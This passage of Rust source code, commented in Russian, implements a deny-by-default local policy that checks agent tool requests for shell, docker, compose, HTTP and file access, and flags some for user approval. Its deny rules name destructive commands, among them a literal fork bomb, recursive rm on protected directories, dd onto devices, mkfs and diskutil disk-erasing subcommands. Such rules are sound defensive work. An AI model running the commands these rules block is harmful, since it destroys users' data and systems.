//! Локальная политика исполнения (§10.7, §17.2): независима от серверных решений,
//! повторная проверка ДО исполнения, deny-by-default. Решение содержит причины.

use std::path::{Path, PathBuf};

use serde::{Deserialize, Serialize};
use serde_json::Value;

use protocol::execution::ToolRequest;

use crate::executor::compose::ComposeAction;
use crate::executor::docker::DockerAction;
use crate::executor::files::normalize;

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct PolicyReason {
    pub code: String,
    pub detail: String,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct PolicyDecision {
    pub allowed: bool,
    /// Операция требует явного решения пользователя (§10.5 п.4).
    pub require_human: bool,
    pub reasons: Vec<PolicyReason>,
}

impl PolicyDecision {
    fn deny(code: &str, detail: impl Into<String>) -> Self {
        Self {
            allowed: false,
            require_human: false,
            reasons: vec![PolicyReason {
                code: code.to_string(),
                detail: detail.into(),
            }],
        }
    }

    fn allow(require_human: bool, reasons: Vec<PolicyReason>) -> Self {
        Self {
            allowed: true,
            require_human,
            reasons,
        }
    }
}

/// Локальная политика узла. `Default` — deny-by-default: пустые allowlist-и означают,
/// что ни один инструмент, каталог, контейнер или хост не разрешён.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct LocalPolicy {
    pub allowed_tools: Vec<String>,
    pub allowed_working_dirs: Vec<PathBuf>,
    pub allowed_docker_containers: Vec<String>,
    pub allowed_compose_projects: Vec<String>,
    pub http_methods: Vec<String>,
    pub http_allowed_hosts: Vec<String>,
    pub http_allowed_ports: Vec<u16>,
    pub http_max_redirects: u32,
    pub http_timeout_seconds: u64,
    pub http_max_body_bytes: usize,
    pub max_timeout_seconds: u64,
    pub max_output_bytes: usize,
    /// Неограниченный shell выключен по умолчанию (§10.7).
    pub shell_allow_arbitrary: bool,
    pub shell_command_allowlist: Vec<String>,
}

impl Default for LocalPolicy {
    fn default() -> Self {
        Self {
            allowed_tools: Vec::new(),
            allowed_working_dirs: Vec::new(),
            allowed_docker_containers: Vec::new(),
            allowed_compose_projects: Vec::new(),
            http_methods: Vec::new(),
            http_allowed_hosts: Vec::new(),
            http_allowed_ports: Vec::new(),
            http_max_redirects: 0,
            http_timeout_seconds: 30,
            http_max_body_bytes: 2 * 1024 * 1024,
            max_timeout_seconds: 600,
            max_output_bytes: 256 * 1024,
            shell_allow_arbitrary: false,
            shell_command_allowlist: Vec::new(),
        }
    }
}

impl LocalPolicy {
    /// Разумная стартовая политика десктопа: известные read-only/безопасные команды,
    /// каталоги пользователя, loopback-HTTP. Команды вне allowlist — не молчаливый
    /// отказ, а предложение пользователю (§10.5 п.4); разрушительные операции
    /// запрещены безусловно (check_destructive).
    pub fn desktop_default() -> Self {
        let home = std::env::var("HOME")
            .map(PathBuf::from)
            .unwrap_or_else(|_| PathBuf::from("/"));
        let cwd = std::env::current_dir().unwrap_or_else(|_| home.clone());
        Self {
            allowed_tools: vec![
                "shell".into(),
                "docker".into(),
                "docker_compose".into(),
                "http".into(),
                "files".into(),
            ],
            allowed_working_dirs: vec![home, cwd],
            allowed_docker_containers: Vec::new(),
            allowed_compose_projects: Vec::new(),
            http_methods: vec!["GET".into(), "HEAD".into(), "POST".into()],
            http_allowed_hosts: vec!["127.0.0.1".into(), "localhost".into(), "*.local".into()],
            http_allowed_ports: vec![80, 443, 3000, 5173, 8000, 8080, 8443],
            http_max_redirects: 3,
            http_timeout_seconds: 30,
            http_max_body_bytes: 2 * 1024 * 1024,
            max_timeout_seconds: 600,
            max_output_bytes: 256 * 1024,
            shell_allow_arbitrary: false,
            shell_command_allowlist: vec![
                "ls".into(),
                "cat".into(),
                "echo".into(),
                "pwd".into(),
                "head".into(),
                "tail".into(),
                "grep".into(),
                "find".into(),
                "git".into(),
                "docker".into(),
                "npm".into(),
                "npx".into(),
                "node".into(),
                "cargo".into(),
                "rustc".into(),
                "uname".into(),
                "whoami".into(),
                "date".into(),
                "env".into(),
                "ps".into(),
                "sleep".into(),
                // Read-only информация о системе/дисках (запросы «сколько
                // свободного места» и т.п.). `diskutil` сознательно вне
                // списка: его управляющие подкоманды разрушительны и
                // отсекаются безусловно (DESTRUCTIVE_DISKUTIL).
                "df".into(),
                "du".into(),
                "stat".into(),
                "mount".into(),
                "sw_vers".into(),
                "hostname".into(),
                "id".into(),
                "uptime".into(),
            ],
        }
    }

    pub fn evaluate(&self, request: &ToolRequest) -> PolicyDecision {
        if !self.allowed_tools.iter().any(|t| t == &request.tool_id) {
            return PolicyDecision::deny(
                "tool_not_allowed",
                format!("инструмент `{}` не входит в allowlist узла", request.tool_id),
            );
        }
        if let Some(timeout) = request.timeout_seconds {
            if timeout > self.max_timeout_seconds {
                return PolicyDecision::deny(
                    "timeout_exceeded",
                    format!("таймаут {timeout}s превышает лимит {}s", self.max_timeout_seconds),
                );
            }
        }
        if let Some(dir) = request.working_directory.as_deref() {
            if let Err(detail) = self.check_dir(Path::new(dir)) {
                return detail;
            }
        }

        let mut human_reasons = Vec::new();
        let decision = match request.tool_id.as_str() {
            "shell" => self.check_shell(request, &request.arguments),
            "docker" => self.check_docker(&request.arguments),
            "docker_compose" => self.check_compose(request, &request.arguments),
            "http" => self.check_http(&request.arguments),
            "files" => self.check_files(&request.arguments),
            other => PolicyDecision::deny("tool_not_allowed", format!("неизвестный инструмент: {other}")),
        };
        if !decision.allowed {
            return decision;
        }
        let mut require_human = decision.require_human;
        if request
            .risk_context
            .as_ref()
            .and_then(|ctx| ctx.get("require_human"))
            .and_then(Value::as_bool)
            .unwrap_or(false)
            || request.requested_capabilities.iter().any(|c| c == "human_approval")
        {
            require_human = true;
            human_reasons.push(PolicyReason {
                code: "human_approval_required".into(),
                detail: "запрос помечен как требующий решения пользователя".into(),
            });
        }
        let mut reasons = decision.reasons;
        reasons.extend(human_reasons);
        PolicyDecision::allow(require_human, reasons)
    }

    pub(crate) fn check_dir(&self, dir: &Path) -> Result<(), PolicyDecision> {
        let normalized = normalize(dir).map_err(|e| {
            PolicyDecision::deny("invalid_arguments", format!("некорректный рабочий каталог: {e}"))
        })?;
        if self
            .allowed_working_dirs
            .iter()
            .any(|root| normalized.starts_with(root))
        {
            Ok(())
        } else {
            Err(PolicyDecision::deny(
                "working_dir_not_allowed",
                format!("каталог `{}` вне allowlist", normalized.display()),
            ))
        }
    }

    fn check_shell(&self, request: &ToolRequest, args: &Value) -> PolicyDecision {
        let Some(command) = args.get("command").and_then(Value::as_str) else {
            return PolicyDecision::deny("invalid_arguments", "shell: отсутствует `command`");
        };
        // Fork-бомба: терминальный отказ по сырому тексту — классический вид
        // `:(){ :|:& };:` самозаполняется и не разбирается по словам.
        if command.contains(":(){") && command.contains(";:") {
            return PolicyDecision::deny(
                "destructive_command",
                "shell: fork-бомба — исполнение запрещено безусловно",
            );
        }
        // `cwd` аргумента — явный рабочий каталог вызова (§12.1): те же
        // проверки разрешённых корней, что и у working_directory запроса.
        if let Some(cwd) = args.get("cwd").and_then(Value::as_str) {
            if let Err(decision) = self.check_dir(Path::new(cwd)) {
                return decision;
            }
        }
        let first = command
            .split_whitespace()
            .next()
            .unwrap_or_default()
            .rsplit('/')
            .next()
            .unwrap_or_default();
        if first.is_empty() {
            return PolicyDecision::deny("invalid_arguments", "shell: пустая команда");
        }
        // Docker/Compose через shell проходят проверки соответствующих
        // исполнителей (§12.3) — до веток shell-политики, включая
        // неограниченный shell: allowlist контейнеров/проектов не отключается.
        let dir = args
            .get("cwd")
            .and_then(Value::as_str)
            .map(PathBuf::from)
            .or_else(|| request.working_directory.as_ref().map(PathBuf::from))
            .or_else(|| std::env::current_dir().ok());
        // Команда вне allowlist — не молчаливый отказ, а предложение
        // пользователю: он видит команду и решает (§10.5 п.4). Разрушительные
        // команды отсекаются раньше, внутри проверок вызовов.
        let mut reasons = match self.check_shell_invocations(command, dir.as_deref(), 0) {
            Err(decision) => return decision,
            Ok(reasons) => reasons,
        };
        if self.shell_allow_arbitrary {
            reasons.push(PolicyReason {
                code: "arbitrary_shell".into(),
                detail: "неограниченный shell требует решения пользователя".into(),
            });
        } else if !self
            .shell_command_allowlist
            .iter()
            .any(|allowed| allowed == first)
        {
            reasons.push(PolicyReason {
                code: "command_needs_approval".into(),
                detail: format!(
                    "команда `{first}` не входит в allowlist shell — требуется решение пользователя"
                ),
            });
        }
        PolicyDecision::allow(!reasons.is_empty(), reasons)
    }

    /// Терминальный отказ для конкретной команды сегмента: разрушительные
    /// операции (стирание дисков, форматирование, рекурсивное удаление
    /// защищённых корней) запрещены безусловно — даже решение пользователя
    /// не предлагается (§17.2). `args` — аргументы после имени команды.
    fn check_destructive(
        &self,
        name: &str,
        args: &[String],
        dir: Option<&Path>,
    ) -> Result<Vec<PolicyReason>, PolicyDecision> {
        let deny = |detail: String| {
            Err(PolicyDecision::deny("destructive_command", detail))
        };
        if name == "rm" && is_recursive_rm(args) {
            // Рекурсивное удаление защищённых корней (дом, разрешённые каталоги,
            // их предки, корень ФС) — невосстановимая потеря данных.
            for target in rm_targets(args) {
                match resolve_rm_target(&target, dir) {
                    Some(path) if self.is_protected_path(&path) => {
                        return deny(format!(
                            "rm -r: цель `{target}` накрывает защищённый каталог — отказ безусловно"
                        ));
                    }
                    // Некорректный путь при рекурсивном удалении — всегда отказ:
                    // грубый разбор не обязан угадывать его реальный охват.
                    None => {
                        return deny(format!(
                            "rm -r: некорректная цель `{target}` — отказ безусловно"
                        ));
                    }
                    _ => {}
                }
            }
            return Ok(Vec::new());
        }
        if name == "find" && args.iter().any(|w| w == "-delete") {
            // `find` входит в allowlist — при `-delete` корень поиска должен
            // лежать в разрешённых каталогах: иначе он стирает что угодно
            // мимо политики. Внутри корней `-delete` — легитимная чистка
            // (удаляются только совпавшие записи).
            let Some(root) = args.iter().find(|w| !w.starts_with('-')) else {
                return Ok(Vec::new());
            };
            let Some(path) = resolve_rm_target(root, dir) else {
                return deny(format!(
                    "find -delete: некорректный корень `{root}` — отказ безусловно"
                ));
            };
            if !self
                .allowed_working_dirs
                .iter()
                .any(|allowed| path.starts_with(allowed))
            {
                return deny(format!(
                    "find -delete: корень `{root}` вне разрешённых каталогов — отказ безусловно"
                ));
            }
            return Ok(Vec::new());
        }
        if name == "dd" && args.iter().any(|w| w.starts_with("of=/dev/")) {
            return deny("dd: низкоуровневая запись в устройство — отказ безусловно".into());
        }
        if name.starts_with("mkfs") || name.starts_with("newfs") {
            return deny(format!("{name}: форматирование файловой системы — отказ безусловно"));
        }
        if name == "diskutil" {
            if let Some(sub) = args.iter().find(|w| !w.starts_with('-')) {
                if DESTRUCTIVE_DISKUTIL.contains(&sub.as_str()) {
                    return deny(format!(
                        "diskutil {sub}: разрушительная операция с диском — отказ безусловно"
                    ));
                }
            }
        }
        Ok(Vec::new())
    }

    /// Защищённый путь: корень файловой системы, каталог пользователя или
    /// разрешённый корень (путь накрывает их целиком либо совпадает с ними).
    fn is_protected_path(&self, path: &Path) -> bool {
        if path == Path::new("/") {
            return true;
        }
        let covers = |root: &Path| root.starts_with(path);
        if let Ok(home) = std::env::var("HOME") {
            let home = PathBuf::from(home);
            if home == path || covers(&home) {
                return true;
            }
        }
        self.allowed_working_dirs.iter().any(|root| root == path || covers(root))
    }

    /// Проверка вызовов в командной строке shell: docker/compose проходят
    /// проверки соответствующих исполнителей (§12.3). Сегменты разделяются
    /// операторами shell; подстановки `$(...)`/backticks проверяются рекурсивно.
    /// Возвращает причины, требующие решения пользователя (Ok), либо
    /// терминальный отказ (Err).
    fn check_shell_invocations(
        &self,
        command: &str,
        dir: Option<&Path>,
        depth: u8,
    ) -> Result<Vec<PolicyReason>, PolicyDecision> {
        if depth > 3 {
            // Отказ вместо пропуска: глубокая вложенность маскирует вызовы
            // от грубого разбора командной строки.
            return Err(PolicyDecision::deny(
                "command_not_allowed",
                "shell: слишком глубокая вложенность подстановок в команде",
            ));
        }
        let (segments, substitutions) = scan_shell(command);
        let mut reasons = Vec::new();
        for words in &segments {
            reasons.extend(self.check_command_words(words, dir, depth)?);
        }
        for text in &substitutions {
            reasons.extend(self.check_shell_invocations(text, dir, depth + 1)?);
        }
        Ok(reasons)
    }

    /// Первая значимая команда сегмента: обёртки (sudo, env, sh -c, ...)
    /// не снимают проверки — команда за ними проверяется так же.
    fn check_command_words(
        &self,
        words: &[String],
        dir: Option<&Path>,
        depth: u8,
    ) -> Result<Vec<PolicyReason>, PolicyDecision> {
        let Some((name, rest)) = words.split_first() else {
            return Ok(Vec::new());
        };
        match shell_name(name).as_str() {
            "docker" => self.check_docker_cli(rest, dir, depth),
            "docker-compose" => self.check_compose_cli(rest, dir),
            "env" => self.check_command_words(strip_env_args(rest), dir, depth),
            "sudo" | "doas" => {
                self.check_command_words(strip_flags(rest, SUDO_VALUE_FLAGS), dir, depth)
            }
            "nohup" | "time" | "exec" | "command" | "builtin" => {
                self.check_command_words(rest, dir, depth)
            }
            "eval" => self.check_shell_invocations(&rest.join(" "), dir, depth + 1),
            "sh" | "bash" | "zsh" | "dash" | "ksh" => match flag_value(rest, &["-c"]) {
                Some(script) => self.check_shell_invocations(script, dir, depth + 1),
                None => Ok(Vec::new()),
            },
            // Обычная команда: сначала разрушительность (терминально),
            // остальное решает allowlist shell (check_shell).
            _ => self.check_destructive(&shell_name(name), rest, dir),
        }
    }

    /// Проверки docker-исполнителя (§12.3) для вызовов через shell: allowlist
    /// контейнеров, ограниченный exec. Неизвестные подкоманды запрещены:
    /// `docker run`/`rm`/`kill` создают и уничтожают контейнеры в обход
    /// allowlist (deny-by-default, §10.7). Команда exec вне allowlist —
    /// предложение пользователю (причина возвращается наверх).
    fn check_docker_cli(
        &self,
        words: &[String],
        dir: Option<&Path>,
        depth: u8,
    ) -> Result<Vec<PolicyReason>, PolicyDecision> {
        if words.first().map(String::as_str) == Some("compose") {
            return self.check_compose_cli(&words[1..], dir);
        }
        let leading = strip_flags(words, &[]);
        let Some((action, rest)) = leading.split_first() else {
            return Ok(Vec::new()); // `docker` без подкоманды — вывод справки
        };
        if DOCKER_READONLY.contains(&action.as_str()) {
            return Ok(Vec::new());
        }
        if !DOCKER_CONTAINER_ACTIONS.contains(&action.as_str()) {
            return Err(PolicyDecision::deny(
                "command_not_allowed",
                format!("docker: подкоманда `{action}` не разрешена локальной политикой"),
            ));
        }
        let positional = strip_flags(rest, docker_value_flags(action));
        let Some((container, inner)) = positional.split_first() else {
            return Err(PolicyDecision::deny(
                "invalid_arguments",
                format!("docker {action}: не указано имя контейнера"),
            ));
        };
        if !self
            .allowed_docker_containers
            .iter()
            .any(|c| c == container)
        {
            return Err(PolicyDecision::deny(
                "container_not_allowed",
                format!("контейнер `{container}` не входит в allowlist"),
            ));
        }
        if action == "exec" {
            let command = inner.join(" ");
            if command.trim().is_empty() {
                return Err(PolicyDecision::deny(
                    "invalid_arguments",
                    "docker exec: отсутствует `command`",
                ));
            }
            let inner_name = shell_name(inner.first().map(String::as_str).unwrap_or_default());
            let mut reasons = Vec::new();
            if !self.shell_allow_arbitrary
                && !self.shell_command_allowlist.iter().any(|a| *a == inner_name)
            {
                reasons.push(PolicyReason {
                    code: "command_needs_approval".into(),
                    detail: format!(
                        "команда `{inner_name}` внутри docker exec не входит в allowlist — требуется решение пользователя"
                    ),
                });
            }
            // Команда exec исполняется внутри контейнера — вложенные вызовы
            // docker проверяются так же, как прямые.
            reasons.extend(self.check_command_words(inner, dir, depth)?);
            return Ok(reasons);
        }
        Ok(Vec::new())
    }

    /// Проверки compose-исполнителя (§12.3) для `docker compose`/`docker-compose`
    /// через shell: каталог проекта из разрешённых корней, проект из allowlist,
    /// compose-файл — внутри каталога проекта.
    fn check_compose_cli(&self, words: &[String], dir: Option<&Path>) -> Result<Vec<PolicyReason>, PolicyDecision> {
        let project_dir = flag_value(words, &["--project-directory"])
            .map(PathBuf::from)
            .or_else(|| dir.map(PathBuf::from));
        let Some(project_dir) = project_dir else {
            return Err(PolicyDecision::deny(
                "invalid_arguments",
                "compose: не указан каталог проекта",
            ));
        };
        if let Err(decision) = self.check_dir(&project_dir) {
            return Err(decision);
        }
        if !self.allowed_compose_projects.is_empty() {
            let name = project_dir
                .file_name()
                .map(|n| n.to_string_lossy().to_string())
                .unwrap_or_default();
            if !self.allowed_compose_projects.iter().any(|p| p == &name) {
                return Err(PolicyDecision::deny(
                    "project_not_allowed",
                    format!("проект `{name}` не входит в allowlist"),
                ));
            }
        }
        for (i, word) in words.iter().enumerate() {
            if matches!(word.as_str(), "-f" | "--file") {
                if let Some(file) = words.get(i + 1) {
                    if !path_within(file, &project_dir) {
                        return Err(PolicyDecision::deny(
                            "invalid_arguments",
                            format!("compose: файл `{file}` вне каталога проекта"),
                        ));
                    }
                }
            }
        }
        let positional = strip_flags(words, COMPOSE_VALUE_FLAGS);
        let Some((action, _)) = positional.split_first() else {
            return Err(PolicyDecision::deny(
                "invalid_arguments",
                "compose: не указано действие",
            ));
        };
        if !COMPOSE_ACTIONS.contains(&action.as_str()) {
            return Err(PolicyDecision::deny(
                "invalid_arguments",
                format!("compose: неизвестное действие `{action}`"),
            ));
        }
        Ok(Vec::new())
    }

    fn check_docker(&self, args: &Value) -> PolicyDecision {
        let Some(action) = args.get("action").and_then(Value::as_str) else {
            return PolicyDecision::deny("invalid_arguments", "docker: отсутствует `action`");
        };
        if DockerAction::parse(action).is_none() {
            return PolicyDecision::deny("invalid_arguments", format!("docker: неизвестное действие `{action}`"));
        }
        if action == "ps" {
            return PolicyDecision::allow(false, Vec::new());
        }
        let Some(container) = args.get("container").and_then(Value::as_str) else {
            return PolicyDecision::deny("invalid_arguments", "docker: отсутствует `container`");
        };
        if !self
            .allowed_docker_containers
            .iter()
            .any(|c| c == container)
        {
            return PolicyDecision::deny(
                "container_not_allowed",
                format!("контейнер `{container}` не входит в allowlist"),
            );
        }
        if action == "exec" {
            let command = args.get("command").and_then(Value::as_str).unwrap_or_default();
            if command.trim().is_empty() {
                return PolicyDecision::deny("invalid_arguments", "docker exec: отсутствует `command`");
            }
            let first = command.split_whitespace().next().unwrap_or_default();
            if !self.shell_allow_arbitrary
                && !self.shell_command_allowlist.iter().any(|a| a == first)
            {
                // Команда внутри exec вне allowlist — предложение пользователю,
                // как и та же команда через shell (§10.5 п.4).
                return PolicyDecision::allow(
                    true,
                    vec![PolicyReason {
                        code: "command_needs_approval".into(),
                        detail: format!(
                            "команда `{first}` внутри docker exec не входит в allowlist — требуется решение пользователя"
                        ),
                    }],
                );
            }
        }
        PolicyDecision::allow(false, Vec::new())
    }

    fn check_compose(&self, request: &ToolRequest, args: &Value) -> PolicyDecision {
        let Some(action) = args.get("action").and_then(Value::as_str) else {
            return PolicyDecision::deny("invalid_arguments", "compose: отсутствует `action`");
        };
        if ComposeAction::parse(action).is_none() {
            return PolicyDecision::deny("invalid_arguments", format!("compose: неизвестное действие `{action}`"));
        }
        let dir = args
            .get("directory")
            .and_then(Value::as_str)
            .map(PathBuf::from)
            .or_else(|| request.working_directory.as_ref().map(PathBuf::from));
        let Some(dir) = dir else {
            return PolicyDecision::deny("invalid_arguments", "compose: не указан каталог проекта");
        };
        if let Err(decision) = self.check_dir(&dir) {
            return decision;
        }
        if !self.allowed_compose_projects.is_empty() {
            let name = dir.file_name().map(|n| n.to_string_lossy().to_string()).unwrap_or_default();
            if !self.allowed_compose_projects.iter().any(|p| p == &name) {
                return PolicyDecision::deny(
                    "project_not_allowed",
                    format!("проект `{name}` не входит в allowlist"),
                );
            }
        }
        PolicyDecision::allow(false, Vec::new())
    }

    fn check_http(&self, args: &Value) -> PolicyDecision {
        let Some(method) = args.get("method").and_then(Value::as_str) else {
            return PolicyDecision::deny("invalid_arguments", "http: отсутствует `method`");
        };
        if !self.http_methods.iter().any(|m| m.eq_ignore_ascii_case(method)) {
            return PolicyDecision::deny("method_not_allowed", format!("метод `{method}` не разрешён"));
        }
        let Some(url) = args.get("url").and_then(Value::as_str) else {
            return PolicyDecision::deny("invalid_arguments", "http: отсутствует `url`");
        };
        let Some((scheme, rest)) = url.split_once("://") else {
            return PolicyDecision::deny("invalid_arguments", format!("некорректный URL: {url}"));
        };
        if !scheme.eq_ignore_ascii_case("http") && !scheme.eq_ignore_ascii_case("https") {
            return PolicyDecision::deny("scheme_not_allowed", format!("схема `{scheme}` не поддерживается"));
        }
        let authority = rest.split('/').next().unwrap_or_default();
        let (host, port) = match authority.rsplit_once(':') {
            Some((host, port)) => {
                let Some(port) = port.parse::<u16>().ok() else {
                    return PolicyDecision::deny("invalid_arguments", format!("некорректный порт в {url}"));
                };
                (host.to_string(), port)
            }
            None => {
                let default = if scheme.eq_ignore_ascii_case("https") { 443 } else { 80 };
                (authority.to_string(), default)
            }
        };
        let host_ok = self.http_allowed_hosts.iter().any(|pattern| {
            let pattern = pattern.to_ascii_lowercase();
            let host = host.to_ascii_lowercase();
            match pattern.strip_prefix("*.") {
                Some(suffix) => host.ends_with(suffix) && host.len() > suffix.len(),
                None => pattern == "*" || pattern == host,
            }
        });
        if !host_ok {
            return PolicyDecision::deny("host_not_allowed", format!("хост `{host}` не разрешён"));
        }
        if !self.http_allowed_ports.contains(&port) {
            return PolicyDecision::deny("port_not_allowed", format!("порт `{port}` не разрешён"));
        }
        if let Some(redirects) = args.get("max_redirects").and_then(Value::as_u64) {
            if redirects > u64::from(self.http_max_redirects) {
                return PolicyDecision::deny(
                    "redirects_exceeded",
                    format!("редиректы {redirects} превышают лимит {}", self.http_max_redirects),
                );
            }
        }
        PolicyDecision::allow(false, Vec::new())
    }

    fn check_files(&self, args: &Value) -> PolicyDecision {
        let Some(action) = args.get("action").and_then(Value::as_str) else {
            return PolicyDecision::deny("invalid_arguments", "files: отсутствует `action`");
        };
        if !matches!(action, "read" | "write" | "append" | "list") {
            return PolicyDecision::deny("invalid_arguments", format!("files: неизвестное действие `{action}`"));
        }
        let Some(path) = args.get("path").and_then(Value::as_str) else {
            return PolicyDecision::deny("invalid_arguments", "files: отсутствует `path`");
        };
        if let Err(decision) = self.check_dir(Path::new(path)) {
            return decision;
        }
        if matches!(action, "write" | "append") {
            let content_len = args
                .get("content")
                .and_then(Value::as_str)
                .map(str::len)
                .unwrap_or(0);
            if content_len > self.max_output_bytes {
                return PolicyDecision::deny(
                    "output_limit_exceeded",
                    format!("размер записи {content_len} байт превышает лимит {}", self.max_output_bytes),
                );
            }
        }
        PolicyDecision::allow(false, Vec::new())
    }
}

/// Read-only подкоманды docker без адресации контейнера (снимок состояния).
const DOCKER_READONLY: &[&str] = &["ps", "images", "version", "info", "help"];

/// Разрушительные подкоманды `diskutil`: стирание/разметка дисков запрещены
/// безусловно — даже решение пользователя не предлагается (§17.2).
const DESTRUCTIVE_DISKUTIL: &[&str] = &[
    "eraseDisk",
    "eraseVolume",
    "partitionDisk",
    "reformat",
    "resizeDisk",
    "splitPartition",
    "mergePartitions",
    "addPartition",
    "deletePartition",
];

/// Рекурсивный ли `rm`: флаги `-r`/`-R`/`--recursive`, включая составные
/// (`-rf`, `-fr`). Длинные флаги проверяются точным совпадением, чтобы
/// `--Interactive` не сработал как рекурсивный из-за буквы `r`.
fn is_recursive_rm(args: &[String]) -> bool {
    args.iter().any(|word| {
        if let Some(long) = word.strip_prefix("--") {
            return long == "recursive";
        }
        word.starts_with('-')
            && word.len() > 1
            && word[1..].chars().any(|c| c == 'r' || c == 'R')
    })
}

/// Цели `rm`: позиционные слова после `--` и не-флаги до него.
fn rm_targets(args: &[String]) -> Vec<String> {
    let mut targets = Vec::new();
    let mut after_dashdash = false;
    for word in args {
        if after_dashdash {
            targets.push(word.clone());
        } else if word == "--" {
            after_dashdash = true;
        } else if !word.starts_with('-') {
            targets.push(word.clone());
        }
    }
    targets
}

/// Развёртывание цели `rm`/`find` в абсолютный нормализованный путь:
/// `~` и `$HOME` раскрываются в домашний каталог, `/*` — в корень,
/// относительный путь — от рабочего каталога вызова. `None` —
/// некорректный путь (например, выход за корень через `..`).
fn resolve_rm_target(target: &str, dir: Option<&Path>) -> Option<PathBuf> {
    let (base, _glob) = match target.strip_suffix("/*") {
        Some(base) => (base, true),
        None => (target, false),
    };
    let home = std::env::var("HOME").ok().map(PathBuf::from);
    let expanded = if base == "~" || base == "$HOME" {
        home?
    } else if let Some(rest) = base.strip_prefix("~/").or(base.strip_prefix("$HOME/")) {
        home?.join(rest)
    } else {
        PathBuf::from(base)
    };
    let absolute = if expanded.is_absolute() {
        expanded
    } else {
        dir?.join(expanded)
    };
    normalize(&absolute).ok()
}

/// Подкоманды docker, чей первый позиционный аргумент — контейнер:
/// проверяются по allowlist контейнеров (§12.3).
const DOCKER_CONTAINER_ACTIONS: &[&str] = &[
    "attach", "diff", "exec", "export", "inspect", "kill", "logs", "pause", "port",
    "rename", "restart", "rm", "start", "stats", "stop", "top", "unpause", "update",
    "wait",
];

/// Действия docker compose — как у compose-исполнителя.
const COMPOSE_ACTIONS: &[&str] = &["config", "up", "down", "restart", "logs", "ps"];

/// Флаги compose, принимающие значение.
const COMPOSE_VALUE_FLAGS: &[&str] = &[
    "-f", "--file", "-p", "--project-name", "--profile", "--env-file", "--project-directory",
];

/// Флаги sudo/doas, принимающие значение.
const SUDO_VALUE_FLAGS: &[&str] = &[
    "-u", "-g", "-p", "-h", "-C", "-T", "-U", "-r", "-t", "-D", "--user", "--group",
    "--prompt", "--host", "--close-from", "--command-chdir", "--role", "--type",
    "--other-user", "--cwd",
];

/// Флаги docker-подкоманд, принимающие значение (для поиска имени контейнера).
fn docker_value_flags(action: &str) -> &'static [&'static str] {
    match action {
        "logs" => &["--tail", "-n", "--since", "--until"],
        "inspect" => &["--format", "-f", "--type"],
        "start" => &["--checkpoint-dir"],
        "stop" | "restart" => &["-t", "--time"],
        "exec" => &[
            "-u", "--user", "-e", "--env", "-w", "--workdir", "--detach-keys",
        ],
        "kill" => &["-s", "--signal"],
        "stats" => &["--format"],
        "update" => &[
            "-m", "--memory", "--memory-swap", "-c", "--cpu-shares", "--cpus",
            "--cpuset-cpus", "--cpuset-mems", "--kernel-memory", "--restart",
            "--blkio-weight",
        ],
        _ => &[],
    }
}

/// Имя команды для сопоставления: без каталога и экранирования обратным слэшем.
fn shell_name(word: &str) -> String {
    word.replace('\\', "")
        .rsplit('/')
        .next()
        .unwrap_or_default()
        .to_string()
}

/// Позиционные слова после пропуска ведущих флагов (и их значений).
fn strip_flags<'a>(words: &'a [String], value_flags: &[&str]) -> &'a [String] {
    let mut i = 0;
    while i < words.len() && words[i].starts_with('-') {
        i += 1 + usize::from(value_flags.contains(&words[i].as_str()));
    }
    &words[i.min(words.len())..]
}

/// Аргументы после префикса `env`: пропускаются флаги и присвоения NAME=VALUE.
fn strip_env_args(words: &[String]) -> &[String] {
    let value_flags = ["-u", "-C", "--unset", "--chdir", "--split-string"];
    let mut i = 0;
    while i < words.len() {
        let word = words[i].as_str();
        if word.starts_with('-') {
            i += 1 + usize::from(value_flags.contains(&word));
        } else if word.contains('=') {
            i += 1;
        } else {
            break;
        }
    }
    &words[i.min(words.len())..]
}

/// Значение флага из списка (`-f value`).
fn flag_value<'a>(words: &'a [String], flags: &[&str]) -> Option<&'a str> {
    words
        .iter()
        .position(|w| flags.contains(&w.as_str()))
        .and_then(|i| words.get(i + 1))
        .map(String::as_str)
}

/// Файл относится к каталогу проекта: абсолютный — под каталогом,
/// относительный — без выхода за него через `..`.
fn path_within(file: &str, dir: &Path) -> bool {
    let path = Path::new(file);
    if path.is_absolute() {
        return normalize(path)
            .map(|n| n.starts_with(dir))
            .unwrap_or(false);
    }
    !path
        .components()
        .any(|c| matches!(c, std::path::Component::ParentDir))
}

/// Содержимое сбалансированных скобок: от скобки `(` на позиции `open` до
/// парной `)` — текст (без внешних скобок) и позицию за закрывающей.
fn take_balanced(chars: &[char], open: usize) -> (String, usize) {
    let mut depth = 1usize;
    let mut text = String::new();
    let mut quote: Option<char> = None;
    let mut i = open + 1;
    while i < chars.len() {
        let c = chars[i];
        match quote {
            Some(q) => {
                if c == q {
                    quote = None;
                }
                text.push(c);
            }
            None => match c {
                '\'' | '"' => {
                    quote = Some(c);
                    text.push(c);
                }
                '(' => {
                    depth += 1;
                    text.push(c);
                }
                ')' => {
                    depth -= 1;
                    if depth == 0 {
                        return (text, i + 1);
                    }
                    text.push(c);
                }
                _ => text.push(c),
            },
        }
        i += 1;
    }
    (text, chars.len())
}

/// Разбор командной строки shell: сегменты (разделители `;`, `|`, `&`,
/// перевод строки) из слов с учётом кавычек и исполняемые подстановки
/// `$(...)`/backticks — их содержимое проверяется как отдельная команда.
fn scan_shell(command: &str) -> (Vec<Vec<String>>, Vec<String>) {
    let chars: Vec<char> = command.chars().collect();
    let mut segments: Vec<Vec<String>> = vec![Vec::new()];
    let mut substitutions: Vec<String> = Vec::new();
    let mut word = String::new();
    let mut quote: Option<char> = None;
    let mut i = 0;
    while i < chars.len() {
        let c = chars[i];
        match quote {
            Some('\'') => {
                if c == '\'' {
                    quote = None;
                } else {
                    word.push(c);
                }
                i += 1;
                continue;
            }
            Some('"') => {
                match c {
                    '"' => quote = None,
                    // подстановка внутри двойных кавычек тоже исполняется
                    '$' if chars.get(i + 1) == Some(&'(') => {
                        let (text, end) = take_balanced(&chars, i + 1);
                        substitutions.push(text);
                        i = end;
                        continue;
                    }
                    _ => word.push(c),
                }
                i += 1;
                continue;
            }
            _ => {}
        }
        match c {
            '\'' => quote = Some('\''),
            '"' => quote = Some('"'),
            '$' if chars.get(i + 1) == Some(&'(') => {
                let (text, end) = take_balanced(&chars, i + 1);
                substitutions.push(text);
                i = end;
                continue;
            }
            '`' => {
                let mut text = String::new();
                let mut j = i + 1;
                while j < chars.len() && chars[j] != '`' {
                    text.push(chars[j]);
                    j += 1;
                }
                substitutions.push(text);
                i = (j + 1).min(chars.len());
